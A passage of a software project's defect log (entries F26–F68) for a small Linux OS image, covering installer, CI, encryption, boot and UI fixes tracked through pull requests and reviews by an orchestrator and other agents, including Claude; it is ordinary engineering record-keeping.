- F26 (minor, .github/workflows/vm.yml, B, CLOSED 2026-12-25): the first run warned that actions/checkout and actions/upload-artifact v4 target Node.js 20. Pins bumped to checkout v7.0.1, upload-artifact v7.0.2, download-artifact v8.0.2 (all node24, SHA-pinned), together with the `test/ci.list` step of ruling 1.34.
- F27 (major, overlay/usr/sbin/installer + test/installer.sh, B, CLOSED 2026-12-25 in pull request 1 (ecfd8cb), T11.1): the installed kernel command line uses `cryptdm=root root=/dev/mapper/root` and the test asserts `/dev/mapper/root`; the Done-check wants the `PRODUCT_ID-root` mapping. Fix: `${PRODUCT_ID}-root` in the command line and in the assertion.
- F28 (major, overlay/usr/sbin/installer, B, CLOSED 2026-12-25 in pull request 1 (ecfd8cb), T11.1): `state_get` returns 1 without a state file, so under `set -e` `installer next` and `installer get` exit 1 silently on a fresh system; no test covers next/step/get/set/net-state/help. Fix: return 0 with empty output; one check per subcommand in test/installer.sh.
- F29 (major, test/installer.sh, B, CLOSED 2026-12-25 in pull request 1 (ecfd8cb), T11.1): weak assertions. The `lsblk` before/after check passes on two empty files if the live image has no `lsblk`; the `RC=0` match is also satisfied by `DIFF_RC=0` and `MARKER_RC=0`; the host-side hash is taken after the plan, not before. Fix: distinct tags, fail on an empty listing (or compare /proc/partitions), hash before and after the plan.
- F30 (minor, test/installer.sh, test/mkinstalled.sh, test/common.sh, B, CLOSED 2026-12-25 in pull request 1 (ecfd8cb), T11.1): generated passphrases travel in the command string and in `-e LOGIN_PASS=` on host argvs (run.sh, docker, qemu.py), against the secrets rule; the pattern predates the branch for PASS and the branch extends it. Fix: 0600 files under out/test read through the /work mount.
- F31 (minor, overlay/usr/sbin/installer, test/answers.toml, B, CLOSED 2026-12-25 in pull request 1 (ecfd8cb), T11.1): no cleanup when `installer run` fails mid-way (mounts and the LUKS mapping stay open, a rerun is refused); `plan --dry-run` creates /run/installer; `hostname = "rangos-test"` hard-codes the product id; the UUID sed can match PARTUUID; `#` inside a quoted answers value is stripped. Fix: EXIT trap, no state dir on plan, neutral hostname, anchored patterns.
- F32 (minor, .github/workflows/vm.yml:207, A, CLOSED 2026-12-25): the publish job commits to gh-pages as `rangos-ci` with the no-reply address of the user `ci`; that address is the no-reply address of an unrelated GitHub account named `ci`, so the repository's contributor list shows a stranger (4 commits on gh-pages). Fix: commit as the `github-actions[bot]` identity (its numeric-id no-reply address). The 4 existing commits keep the wrong attribution unless gh-pages is rewritten (a force push: the user decides). User ruling 2026-12-25: "fixa tutto, riscrivi la storia, e voglio che usi la mia identita'" (fix everything, rewrite the history, use my identity). Done: workflow fixed (2cb83e3, merged); gh-pages rewritten to the bot identity and force-pushed (6bd2d70 -> ffd6016, trees identical); the session's 4 plan commits on main re-authored as the owner and force-pushed (c0737b6 -> f2e5a4e, trees identical); the owner identity rule is in plan/README.md. Open: task/T11.1 still has assistant-identity commits, to be re-authored before its merge. Verified: main run 51770532636 green, its report commit 4939d4e on gh-pages is authored by github-actions[bot]; all 5 gh-pages commits now carry that identity.
- F33 (minor, overlay/usr/sbin/installer, overlay/usr/sbin/os-data-init, test/common.sh, B, OPEN 2026-12-25, from the T11.1 second review and the worker's notes): (a) the installer's failure cleanup lazily unmounts anything below /mnt, also mounts it did not make, when /mnt is a plain directory with foreign mounts below it; (b) `installer step <name>` writes any string, also one with a newline, into the state file; (c) `installer next` after the last step exits 1 with no message; (d) `os-data-init` run directly leaves its LUKS mapping open when it fails after luksOpen; (e) `qemu_py` replaces the caller's EXIT trap when called outside a subshell; (f) `user` and `hostname` from the answers file are not validated. Fix: with T11.15 or T11.3 (the next installer tasks), or its own small pull request.
- F34 (minor, .github/workflows/vm.yml, B, CLOSED 2026-12-25, pull request 2 squash-merged as 32a871b; on that pull request the pull_request-event run was skipped and the push run was green): a branch with an open pull request got two identical `vm` runs per push (push and pull_request events). Fix: the test job skips the pull_request event unless the head is a fork; publish does not run when test was skipped.
- F35 (minor, overlay/usr/sbin/installer, B, OPEN 2026-12-25, from T04.13): the installed system enables no network service (no DHCP on first boot); `mirror_branch` hard-codes a fallback mirror and branch. Fix: with the next installer task, or its own pull request. First half (no network service on the installed disk) FIXED 2026-12-25 by ebaf335 (T05.2: DHCP on eth0); the hard-coded fallback mirror stays open.
- F36 (minor, views/, B, OPEN 2026-12-25, from T07.2): `processes.view` now runs `kill -- {ps.pid!}`: a raw value is exempt from the leading-dash rule, and after `--` a negative pid addresses a process group, so the safety rests on `ps` printing only positive pids; D07.3 offers no safer form for `kill` (a numeric-only placeholder kind would). The empty/NUL/newline rows of D07.3 are ambiguous and were read as an empty neighbouring placeholder, value plus NUL, value plus newline. `view-core/src/lib.rs` points to `plan/views-spec.md`; the 1.1 grammar is documented nowhere outside plan/. Fix: with the next views task (T07.4 or the TUI), where `runtime::argv` gets its first caller.
- F37 (minor, plan/design/08-session-ui.md D08.7, B, OPEN 2026-12-25, from T08.11): the error colour `#ff6b6b` on `#14161b` computes to 6.5:1, under D08.7's own 7:1 target. Fix: with T08.6 (theme and contrast).
- F38 (minor, overlay/usr/sbin/installer, B, CLOSED 2026-12-25, from T04.13): `sort` masks a failed `apk info -v` after partial output, so the first /etc commit can list an incomplete package set. Fix in pull request 8 (task/F38, c2f6d9e): check apk before sorting. Host regression reproduced on 29176f7 and passed under sh and bash after the fix. VM run 51775280308 passed the partial, empty and sorted cases and both installer boots. Independent review by Claude on c2f6d9e found no blocker. Squash-merged as b8f2224.
- F39 (major, security, overlay/usr/sbin/installer, B, OPEN 2026-12-25, from T10.12): on the installed system root's password field in /etc/shadow is empty (`INFO root password field: empty` in CI run 51775475476): the installer creates the user but never locks root, so a console login or `su` as root may need no password. Not yet tested whether it does. Fix: lock root in `installer run` before the /etc commit, with a check on the installed disk; asked of the T05.2 branch, which is deciding the privilege route in the same file. FIXED 2026-12-25 by ebaf335 (T05.2): root is locked on the installed disk; checked in test/ao.sh.
- F40 (minor, test/, B, CLOSED 2026-12-25, from T10.12): `os-data-init` prints the LUKS recovery key, and the tests let it reach the public CI log (throwaway test disks, but the secrets rule says never in a report). Also: the harness leaves a user-owned `/tmp/cmd.sh` on the installed disk; the plan's literal audit command (`! -uid 0`) does not run on the installed system's `find` (`-user 0` does). Fixed in pull request 14, squash-merged as fdab962 after Claude reviewed 809fee6. Mode-0600 capture in the guest, duplicate check before replay, stop on a positive secret scan, command file unlinked before execution. VM 51779999265 passed: five guest capture notices, no raw recovery key lines in the job log, failed install then successful retry, ownership negative control and desktop smoke. Host checks passed under sh, bash and dash. New disk tests must use the same helper (pull request 12).
- F41 (minor, the `rang`/`ao` dispatcher help text, B, OPEN 2026-12-25, from T10.17's captures): `rang --help` and `ao --help` in the image still describe the design from before ruling 1.24 (rebuild from /data/recipe into a new slot, `ao try` in RAM only, `--app` into the /data apps sysroot). Fix: `ao` with T05.2; `rang` verbs as each lands, or one pass over the dispatcher table.
- F42 (minor, build.sh, B, OPEN 2026-12-25, from T09.3): the SBOM differs between two builds of the same tree because the initramfs stub `.apk` is signed with a fresh key each build, so its SHA-256 changes; `systemd-efistub` and `ukify` come unpinned from the build container. Fix: with the reproducible-build task of area 9 (a fixed or no signature for the local stub; pin the two tools). 2026-12-25: pull request 27 (T02.2) closes the stub and efistub/ukify pinning; the stub is still absent from the SBOM.
- F43 (major, overlay/usr/sbin/installer, B, OPEN 2026-12-25, from T04.5): the installer does not put `rang` (nor, presumably, `ao` and `vw`) on the installed disk: the backup test copies it; it may also not write the product's `os-release` into the target (read from the code, not checked in a VM). Fix: asked of the T05.2 branch if `ao` needs the same; else with T11.15. 2026-12-25, from T10.11's worker: looks fixed on main (the installer copies the tools now; `test/backup.sh` still copies `rang` itself, no longer needed). To verify by the orchestrator before the header changes; see also F63 (no `vw` on the installed system).
- F44 (minor, build.sh, recipe.conf, B, OPEN 2026-12-25, from T01.3): `die "msg" 2` prints the exit code inside the message; `LOCK_UPDATE=1` never reaches the build container; `efi` reuses an existing rootfs after a recipe change; `udev-settle` starts on the hardware variants though D03.1 says it is not enabled; scripts that source `recipe.conf` reset an environment `VARIANT`; with three lock files a mirror update of any pinned package turns CI red until relocked; `docs/recipe.md` (D02.7) does not exist; T02.8's "core-vm at or below 22 MB" is already exceeded. 2026-12-25: pull request 27 (T02.2) closes the `die` message and LOCK_UPDATE parts; a mirror update still stops the build, now naming the package.
- F45 (minor, tools/gen-commands, B, OPEN 2026-12-25, from T05.5 on real data): no generated mise lines (the mise-known names never reach the top 1000 by Debian popularity; the three mise entries are overrides); Contents-amd64 has no arch-independent packages (reportbug, ansible, yt-dlp, meson, pip3 absent; Contents-all would be a sixth source); `alpine.idx` is not committed because two real command names trip the privacy check (a ruling on the guard is needed); 39 commands had their Alpine provider chosen only by name length or alphabet (four fixed by overrides); nothing installs the database into the image yet (T05.6).
- F46 (major, .github/workflows/vm.yml, B, OPEN 2026-12-25, from T05.5's run): the `publish` job joins the repository-wide concurrency group `gh-pages-publish` on every branch, also for its dry run; with several branches in flight a pending publish is cancelled by a newer one (run 51781130515: `publish` cancelled, run `cancelled` though `test` passed), and the real publish of a run on main can be displaced the same way. Fix: only the real publish uses the shared group, a dry run gets a group of its own (branch task/F46, 35ee975, CI run 51782437298: test and publish success); pull request 18, in review. Not verified until merged: that a publish on main is no longer displaced. Residual: two real publishes queued behind a running one still displace each other. FIXED 2026-12-25: pull request 18 squash-merged (review by the other agent: no blocker on 35ee975; main had not changed the workflow since the branch point). To confirm on main: the real publish of the merge's own run, and that a branch run finishing meanwhile is not shown as cancelled. Confirmed on main: run 51808725622 (14dec07) test and publish both success.
- F47 (minor, plan/, B, OPEN 2026-12-25, from the review of T01.3): the core-vm UKI size recorded in the plan and the design (20.6 MB: plan/tasks.md, 01-product.md, 02-boot-image.md, 10-quality.md, design.md) is stale; CI run 51786072571 measures 22,790,144 bytes (22.8 MB, 21.7 MiB), and main's published run 51781524383 shows the same 21.7 MiB. Nothing enforces a size budget yet (T10.7, held). Fix: correct the figures with their date and run id when T10.7 sets the budgets, and say where the 2.2 MB came from. Measured 2026-12-26 on task/T02.3: 23,580,672 bytes. The bound of 22 MB (D10, T02.8) is not met; the owner is asked whether to raise it. ANSWERED 2026-12-26 (ruling 1.43): the bound is 25 MB; the check goes into test/variant-outputs.sh with T02.17.
- F48 (major, plan/design/08-session-ui.md D08.10, A, FIXED 2026-12-25, from T08.12): the measurements leave three questions for the owner; the choice of D08.10 is not changed meanwhile. (a) The selected-row mark U+258C is in neither console font of D03.7 (ter-v16n, ter-v28n): another mark (U+2588 is present) or another font? (b) Two reasons in the candidates table are wrong: rofi does not have the largest dependency set (wofi has: 80 packages, 63.9 MiB), fzf is not a static binary without dependencies. (c) Size does not argue for our own surface skin: on a desktop with sway and foot an existing component adds under 0.25 MiB (fuzzel 198 KiB) against the 6 MiB budget of our skin; the reasons of D08.10 are about function and stand, but the owner should confirm the choice knowing the number. DECIDED 2026-12-25 (ruling 1.42): we keep our own launcher; the mark is a glyph both fonts hold; the two wrong reasons are corrected in D08.10 after pull request 19 lands. Done 2026-12-25 after 1f182b0: D08.10 carries the corrections and the decision. FIXED.
- F49 (major, image/boot, B, OPEN 2026-12-25, from T08.12): in the VM vt1 boots on the kernel's dummy console (80x25, no frame buffer): `simpledrm` is in the image but not loaded at boot; the spike test loads it by hand. The console skin of the launcher (ruling 1.38: a TTY after login) needs a frame buffer console for fonts and palette. Fix: load it at boot (modules list or initramfs), with a boot check that vt1 is a frame buffer console. Root cause: in the virt kernel simpledrm is a module with device-tree aliases only, so coldplug never loads it for the platform device simple-framebuffer. Fix on branch task/F49 (fb9ff40): a modules-load.d entry, loaded by the `modules` service before any getty; cost +1 KiB UKI, +0.06 s. Pull request 22, in review: CI run 51797313633 green, `ci-list: 10 of 10`, console.sh 15 ok (vt1 on 'frame buffer device', 160x50 cells, for the three variants), desktop smoke PASS, log read. Not verified: real hardware; a DIRECT=1 boot. Review by the other agent 2026-12-25: no blocker on fb9ff40. Main merged into the branch by the orchestrator, the test listed in test/ci.d/F49.list (head fc31b0a); merge when CI on that head is green. FIXED 2026-12-25: pull request 22 squash-merged; on the merged head fc31b0a run 51808885749 green, log read by the orchestrator: `ci-list: 12 of 12`, console.sh 15 ok run from its drop-in, ao.sh 48 ok, desktop smoke PASS. Not verified: real hardware; a DIRECT=1 boot. Follow-up: T08.12's test loads the module by hand and D08.10 says 'as booted: dummy device' (pull request 19). Confirmed on main 2026-12-25: run 51811583693 on 3c358e3 (the first main run with pull requests 12, 13 and 22 together; the runs of the commits between were cancelled by the next push), jobs test and publish green, `ci-list: 14 of 14`, console.sh 15 ok, ao.sh 48 ok, vw-run.sh 43 ok, backup.sh 50 ok, installer.sh 54 ok, core-hw and desktop boot, desktop smoke PASS.
- F50 (minor, mixed, B, OPEN 2026-12-25, from T08.12 and T09.1): `hwdrivers` is in the sysinit runlevel although D03 says it is not enabled; D09.14 and D11.5 specify a signed SHA256SUMS for the ISO while D09.6 specifies the manifest (one must go); D09.3 and D09.6 still cite `/data/state`; `build.sh views` and `cli` build without `--locked`.
- F51 (major, test harness and method, B, OPEN 2026-12-25): every task adds one line to test/ci.list, so each merge into main makes every other open branch conflict in that file and need a rebase and a new CI run; with seven pull requests open the cost grows with the square of their number (seen today on pull requests 12, 13, 16, 17, 19, 20 after 11 and 15 landed). Fix: the runner also reads drop-in files `test/ci.d/*.list` (after test/ci.list, sorted by name; a duplicate, an empty file or a wrong suffix is an error), and a new task adds one file there instead of a line in the shared file. Done on branch task/F51 (d487c28), pull request 21, in review: CI run 51796762632 green, `ci-list: 10 of 10` with the self-test run from the first drop-in; the orchestrator ran the self-test, the listing, a duplicate and a wrong suffix on a copy (both refused, rc 2). After it lands: plan/README.md step 3 changes to name the drop-in, and open branches move their line when they are next rebased. FIXED 2026-12-25: pull request 21 squash-merged as bef58ba (review by the other agent: no blocker on d487c28; it ran the runner on its own lists). On main the orchestrator ran `test/ci-list.py --list` and the self-test (all checks passed). Method changed: plan/README.md loop step 3 now names `test/ci.d/<id>.list`. Open branches move their line to a drop-in at their next merge of main; the first is F49 (test/ci.d/F49.list). Left: wording in vm.yml and site/lib.py still says only test/ci.list.
- F52 (major, boot time, A, OPEN 2026-12-25, from the F49 measurements): the boot-to-OS-READY gate of D03.2 is 2.0 s; main measures 2.4 s on the CI runners (published run 51781524383: 2.4 s; five boots in run 51799364182: 2.4 to 2.5 s; single samples vary up to 3.0 s between runners). Nothing enforces the gate yet (T10.7, held). `hwdrivers` is the slowest service of the default variant (0.15 s). To decide with T10.7: lower the boot time, or restate the gate for a CI runner with its measured spread; one sample per run is too noisy to gate on.
- F53 (major, core-hw image, B, OPEN 2026-12-25, from T10.4): under QEMU the core-hw image has only `lo`: `virtio_net.ko` is in the image but no virtio module is loaded, so the variant has no network in the VM it is tested in. Belongs with T02.3 (hardware module set and loading); the smoke suite's network item for the core-hw cell is pending on it and turns into a FAIL by itself once the network works. Also noted by the worker: vm.yml hard-codes the default variant's UKI path.
- F54 (major, installed system, B, FIXED 2026-12-25, from T06.1): the installed system has no `bash`, which Claude Code's shell tool needs: the agent installs and starts but cannot run commands. Fix: `ao claude-code` (or the installer's base set) brings bash; decide which with the design (06-agent.md says the spike installed `bash claude-code` together), and add a check that the agent can run one command. Also noted: once the vendor repository line is added every apk run contacts the vendor host; `claude-code` is protected so `ao` cannot remove the line or the key. Fix in pull request 25 (5bc6c68): `ao claude-code` installs bash in the same transaction and commit; checked in agent.sh. Closes when that lands. FIXED 2026-12-25 by 7fd8364 (pull request 25): bash is installed with the agent; agent.sh checks it.
- F55 (major, cli/src/pkg.rs, B, OPEN 2026-12-25, from the review of T05.2): a package request killed mid-transaction is not rolled back: only the lock is freed, and since the lock file is close-on-exec a child (apk) can still be running when the next request takes the lock. So after a kill, /etc may be dirty or a package installed without its commit, and two apk runs can overlap. Fix: detect and repair an unfinished transaction at the start of the next request (a journal entry under the lock, or `git -C /etc status` plus `apk audit` before any change), and wait for or refuse on a live apk. The reviewer asked that neither crash rollback nor orphan-child serialisation be claimed until then.
- F56 (minor, cli/src/pkg.rs unit test, B, OPEN 2026-12-25, from CI run 51809062701 on task/T09.6): `pkg::tests::the_lock_has_one_holder_at_a_time` (from T05.2) failed once in the core-hw build and passed in the core-vm build of the same run: its last step re-takes the lock with a zero wait. Working diagnosis: a child forked by another test thread holds a copy of the lock's descriptor until its exec, so the lock is momentarily still held; T09.6 adds a test that forks 1333 times. Being confirmed by reproduction by the T09.6 worker; fix in the test (bounded wait), in its own commit. Production is not affected if the diagnosis holds (single-threaded root half, 120 s wait). Confirmed 2026-12-25 by the T09.6 worker: with both tests of the module running, 1 of 40 runs failed; a probe gave 1440 of 20000 zero-wait takes Busy while another thread starts child processes, 0 without; after the test-only fix (3386b2d, on pull request 26: the final take waits a bounded time) 0 of 40, twice. Fixed on main when pull request 26 lands. FIXED 2026-12-25 on main by pull request 26 (commit 3386b2d in it: 0 failures in 40 runs twice, 1 in 40 before).
- F57 (minor, test/launcher-spike-guest.sh, C, OPEN 2026-12-25, from the review of pull request 19): the six candidate measurements of T08.12 fetch the package index from the mirror on every CI run; they are a one-time measurement recorded in D08.10, and a mirror outage or a package update would fail CI for a reason that is not a defect of the image. The reviewer recommends keeping the console checks in CI and moving the network-only measurements to an explicit refresh. Also stale since F49: the test's manual `modprobe simpledrm` branch is now a fallback only. Not claimed.
- F58 (minor, cli/src/pkg.rs, B, OPEN 2026-12-25, from T05.11): two defects of `ao add` noticed by the worker, not reproduced by the orchestrator: it commits the /etc/terminfo files that dependencies install; an uncommitted hand removal from /etc/apk/world followed by `ao add` leaves the committed world naming a purged package. Not claimed.
- F59 (major, plan/design: D01.9 against D09.12, D11.9, D06.9, D10.7, A, OPEN 2026-12-25, from T01.5): the telemetry policy is stated in several places that disagree. D09.12 adds "boot loader entry type" to the machine class, describes the crash content differently and says "no re-prompting" against D01.9's one exception (a release that adds fields); D11.9 keeps crash reports 180 days against D01.9's 90; D06.9 says "no telemetry about the agent" against the provider-kind counter of `usage`; D10.7 still mentions a `hardware` telemetry class, retired by D01.9; D01.9 lists the RAM bucket under both `usage` and machine class. docs/telemetry.md is written from D01.9 and lists these. To settle before T09.10 writes the schema: the orchestrator proposes D01.9 as the one statement and the others corrected to point at it; retention and the agent counter are the owner's to confirm. Not claimed.
- F60 (major, test/showcase-guest.sh and the report site, B, OPEN 2026-12-25, from the owner: "non vedo in CW vw ui", I do not see the vw interface in the published report): since T07.3 landed the showcase runs `vw run disk.view` and `vw run wifi.view`, but captures the screen the moment the buttons appear, before any data: the published frames (run 51813387874) show a title, `fs 0 rows loading`, an empty table and two buttons. The report therefore shows an empty frame where the owner expects to see the interface. Wanted: captures of drawn views with data (wait for rows, not for a button), views whose sources have data in a virtual machine, more than one kind of widget, and a check that a `vw run` capture is not an empty frame. A worker is assigned (branch task/F60). In review 2026-12-25: pull request 32 (1aa2f4f, b7f9faf); CI run 51821181038 green on the first attempt (18 of 18, showcase 89 ok, publish dry-run `check: ok`), log read by the orchestrator: five captures with their data (services with a selection, the filter, text+chart+table, stream+form, the confirmation with its argv); the site checker refuses an empty frame, and the frame that was published fails it. wifi.view dropped (no wireless device in a VM). Correction 2026-12-25: the orchestrator had read the owner's message as about the text captures; the owner then said "intendevo UI in sway" ("I meant the interface in sway"): what they miss is the views interface inside the graphical session. F60 stands as its own defect; the owner's request is F66. Review by the other agent: no code blocker at b7f9faf (site/test.py rerun by the reviewer, 35 checks); asked to reconcile with main and to read the published report afterwards. Merge of main pushed by the orchestrator (51f32d8, no conflict), CI running. FIXED 2026-12-25: pull request 32 squash-merged (run 51828203033 on 51f32d8 green, test and publish dry-run, `ci-list: 24 of 24`, the five `a view with its data, not an empty frame` lines read by the orchestrator). To do: read the published report after the main run completes. Confirmed on main and in the published report: run 51832298160 on 118b543 (test and publish success, `ci-list: 25 of 25`, showcase 89 ok), published as gh-pages 80874d1; the orchestrator served a copy of the published site locally and looked at the page of that run: the services table with its third row selected (57 rows), the filtered packages table (16 of 47), captions and commands above each screen.
- F61 (blocker for real hardware, overlay/usr/sbin/installer and the plan, A, OPEN 2026-12-25, from T02.16): the hardware-detection picker that R02.7, X21.4 and T02.16's Depends line attribute to T11.1 does not exist. The installer installs its base set, which names `linux-firmware-none`, and the answers file's extra packages; it detects nothing. An installed system therefore has no firmware: on a real machine no wireless, no Bluetooth, no processor microcode, possibly no accelerated graphics. No task owns the picker (T11.1 is done without it; the retired pack tasks point at T02.16, which only measures). Needs a task: detect the machine's devices in the live system (the modules loaded and the firmware files they ask for), map them to `linux-firmware-<vendor>` packages, show the pick in `installer plan`, install it, and test it with described machines; T02.16's measured sets and its bound are the starting point. Must land before any install on real hardware (M3 exit at the latest). Task added 2026-12-25: T11.20 (M3; Depends T11.1, T02.16). Not claimed. FIXED 2026-12-26 by T11.20 (93bcc69).
- F62 (minor, build.sh, B, OPEN 2026-12-25, from the review of pull request 20): functions of build.sh run inside an OR list (`fn || rc=$?`), where `set -e` is off, so a failing step inside them is ignored unless checked by hand. Pull request 20 fixes `os_verify`, `views` and `cli`; the worker reports unchecked steps left in `efi`, `iso` and `lock`, and `rootfs` not audited. Not reproduced by the orchestrator. Not claimed.
- F63 (to triage, the installed system and views, A, OPEN 2026-12-25, from T06.6, reported by the worker and not reproduced by the orchestrator): the installed system has no `vw` (the installer does not copy it), while the agent's context and the launcher rely on views there; `vw run <name>` reads the `ID` of os-release, which on the installed system is not the product id (the rule is PRODUCT_ID from the recipe or os-release's own product key, as `ao` does since T05.2); the user's only route to root is `ao` (no doas rule for anything else), which is by design for the agent but leaves the person without a documented way to run a root command. Not claimed. Part fixed 2026-12-25 by pull request 38: the installer copies `vw`. Still open: no views are shipped on the installed system, and `vw run <name>` reads the product id only from os-release.
- F64 (major, overlay/usr/libexec/os/os-data-init, B, OPEN 2026-12-25, from T11.3's run 51819551506): after writing the partition table os-data-init throws away the outcome of telling the kernel (`partprobe ... >/dev/null 2>&1 || true`) and then only waits 5 s for the nodes, never asking again; when the re-read is refused the person reads `partition device nodes did not appear` with no cause. Seen once, with a view polling the disk during the install; not seen in test/installer.sh on main. Claimed 2026-12-25: worker on branch task/F64 (reproduce with a concurrent opener, report the cause, retry within a bound). IN REVIEW 2026-12-25: pull request 37 (e1852b3, 9bac78f, fc47d44, e021707, and 1551e48, the orchestrator's merge of main, no conflict). Reproduced in CI under KVM with the unchanged script: with partition 1 mounted briefly while the tables are written, 9 of 12 rounds failed (run 51828885430; the unseen answer was `partprobe: /dev/vda: Resource busy`). The fix compares the kernel's geometry with the table, asks again for up to 10 s, then waits for the nodes, and otherwise stops before formatting and names what holds the disk. Runs 51832334981 and 51836197605 green (the second read by the orchestrator: `lays the disk out while it is being opened: 6 of 6 rounds`; `held, then released: 10 re-reads were refused, re-read 11 was taken`; `held by a mount: names the cause: /dev/vda1 is mounted on /tmp/f64/held (vfat)`). NOT established: that this is what failed T11.3's run 51819551506 (only an opener of a partition makes the kernel refuse; what held one there is unknown). Also reported, not fixed: the remaining `mdev -s` calls leave /dev/null mode 0660 on core-hw; the mdev handlers of core-vm run unordered, so a late remove can delete nodes added again. Review by the other agent at 1551e48: one safety check, confirmed: at its deadline the settle loop goes on to mkfs when the two nodes exist, even with a handler still at work. Fix round with the worker (one readiness condition about the target disk, used at the deadline too; identity rechecked against sysfs before each format). FIXED 2026-12-25: pull request 37 squash-merged as a8fec54 (review by the other agent: no remaining blocker at f29c864; it repeated the bound check with the new settle function and mocked partition reads). Run 51845410949 on f29c864: `ci-list: 26 of 26`; `a helper at work on the disk, both nodes there: stops at the bound (exit status 1)`, naming the process and its DEVPATH; `a helper at work on another device ...: the layout completes`; `the node of partition 2 swapped ...: says both numbers: /dev/vda2 is device 253:200; the kernel has vda2 as device 253:2`, before and during formatting; the first MiB of each partition unchanged in the stopping cases. One readiness condition (five checks in a row, a margin and not a proof), no way past it; identity confirmed before mkfs.vfat, luksFormat and mkfs.ext4. Adds 45 s to the job. Not verified: the unreadable-environment path; that this caused T11.3's failed run; 4K-native hardware. T11.3 stays blocked until the owner allows a third attempt. Confirmed on main: run 51849563151 on a8fec54, test and publish success, `ci-list: 28 of 28`, the os-data-init test 35 ok.
- F65 (major, views/ `vw run`, B, OPEN 2026-12-25, from F60, reported by the worker and not reproduced by the orchestrator): with its terminal closed `vw run` never exits and spins at 100% of a processor (a hung-up terminal must end it); the example `processes.view` asks `ps` for `pcpu`, which the image's `ps` does not have, so the example cannot load on the image it ships in. Not claimed.
- F66 (major, the report and the graphical smoke, C, OPEN 2026-12-25, from the owner: "non vedo in CW vw ui", then "intendevo UI in sway"): the published report shows sway with a bare terminal and a browser (three screenshots), never the views interface inside sway. The installed disk the smoke runs on has no `vw` at all (F63). Asked: the installer copies `vw` and the example views; the graphical smoke opens views in a terminal in sway, waits for their data, takes screenshots; the report shows them with captions and its checker requires them. Claimed 2026-12-25: worker on branch task/F66, stacked on task/F60 (pull request 32). The launcher as the default surface of sway (D08.10) is not drawn yet (T08.14, after T08.13): the report can show it only then. Worker handed back 2026-12-25: `task/F66` (db97b6f, f643ce8, 17b5c0c, 1f149ed), run 51829720286 green (`ci-list: 18 of 18`; `/usr/bin/vw is on the installed system, 755 root:root`; three pictures `04-vw-services.png`, `05-vw-processes.png`, `06-vw-confirm.png` taken in a terminal window inside sway, each checked against the terminal's text at that moment; the orchestrator read the three screens in the log and saw the worker's local pictures, not the CI ones: the artifact host is not reachable from this session). The branch conflicts with main after the squash of F60 (code files): back with the worker for a merge of main, then the pull request. IN REVIEW 2026-12-25: pull request 38 (head da1c3a1, merges of main 4b68f3c, 884d2a3, da1c3a1; deb4a40 changes T06.6's test as that test asked: it was written to fail the day vw is on the installed system until vw's command lines are checked there, and they now are). Run 51836722450 green: `ci-list: 26 of 26`, the three `view-... (ok)` blocks, `3 view(s) in sway` in the publish dry-run. The CI pictures' pixels are still unseen. Observation recorded on the pull request: a message of rc-status can be taken as a row of the services view; the view language has no stage to drop a line by pattern. FIXED 2026-12-25: pull request 38 squash-merged as ccb16a4 (review by the other agent: no blocker at da1c3a1, after it downloaded and looked at the three CI pictures from the run's artifact: foot under the sway bar at 1280x720, the services table with its third row selected, the process table with its chart, the unmount confirmation with No selected). To do: look at the served page of the first completed main run. Confirmed in the published report: run 51842454133 on ccb16a4 (test and publish success, `ci-list: 27 of 27`), gh-pages 6207385; the orchestrator served a copy of the site and looked at the run's page: the three pictures are there with their captions (the services table with `modules` selected, the processes view with its chart and table, the disk view with the unmount confirmation and No selected), under the three pictures of the desktop and the browser. Sent to the owner.
- F67 (to triage, several places, B, OPEN 2026-12-25, from T07.4, reported by the worker and not reproduced by the orchestrator): the commands database of T05.5 is not shipped in the image (so `rang cnf`, T05.6, has nothing to read there yet); D07.5 and area 04 name different paths for the user's catalogue layer; D07.5 says `ip -j` for machine-readable output, which the image's `ip` does not have; nothing triggers the run-time catalogue build; ten tldr pages (halt, reboot, vi and others) are missing from the commands database. Not claimed. Also reported by the T06.8 worker, same day, not reproduced: stale lines in README ("Korn shell", "no installer"); clippy warnings in `cli/src/pkg.rs` and `sha256.rs`; `cli/target/` is not ignored by git; design 08 says `claude|local|off` for the agent state, the code writes the agent's id; the installed system has no `os-agent-state` service. Part in review with pull request 40 (T05.6): the commands database is shipped in the image and copied by the installer, and the reader's path agrees with it. The rest stays open.
- F68 (CI report, B, OPEN 2026-12-25, from the owner: "e' possibile vedere l'intero video della run ?", is it possible to see the whole video of the run?): the report has still pictures only. Wanted: a video of the graphical run from power-on to the end (boot, unlock, login, sway, the browser, the views), recorded where the picture really is (the graphical test runs sway on its headless backend, see the T10.13 note in test/mkinstalled.sh, so the virtual machine's own display does not show the session: the recording has to be made inside the guest, with a screen recorder or from frames taken at a fixed rate, with packages added to the test disk only, never to the image), published with the run and playable on its page; bounded in size, kept for a bounded number of runs, and checked to show no secret. To start from main once F66 has landed (it changes the same driver and site files; a branch stacked on F66 would conflict as F66 did on F60). With F69 changed to one film of the run, F68 is the graphical segment of that film. With a worker since 2026-12-26 (branch task/F68). IN REVIEW: pull request 46 (ea91957: a05dbe9 plus a merge of main). Run 51929411064 on a05dbe9 green, log read by the orchestrator, `ci-list: 35 of 35`, `UKI identical`: wf-recorder in the guest, on the test disk only; 19.7 s, 198 frames, 118 differ from the one before, the six pictures all found in it; film 449.8 s, 6.13 MiB; sway-up and page-loaded times within the range of 14 earlier runs. A local recording was looked at by the orchestrator. Boot and unlock are left out, and the film says so. The combined head ea91957 green: run 51934646201, `ci-list: 36 of 36`, 197 frames, 121 moving, the six pictures found in it; review by the other agent awaited. Review on ea91957: changes requested, confirmed in the source by the orchestrator: a decoder that fails after some frames is taken for a good recording. Back with its worker. Review round pushed: 86281a2, run 51940613738. Run 51940613738 green, log and diff read by the orchestrator: `ci-list: 36 of 36`, 198 frames held whole before the first is shown, regressions for both passes; posted on pull request 46 for the second review. FIXED 2026-12-26: pull request 46 squash-merged as 074576c after the other agent's second review (no remaining blocker at 86281a2). Known limit: damage the decoder tolerates with exit 0 and equal frame counts goes unnoticed. To look at: the first film published from main with the moving session. CLOSED 2026-12-26: main's run 51946863995 on 9a0668e green, `ci-list: 37 of 37`, published (430df54); the film was looked at: the desktop, the terminal, the browser and the three views move, 19.5 s, all six pictures found.
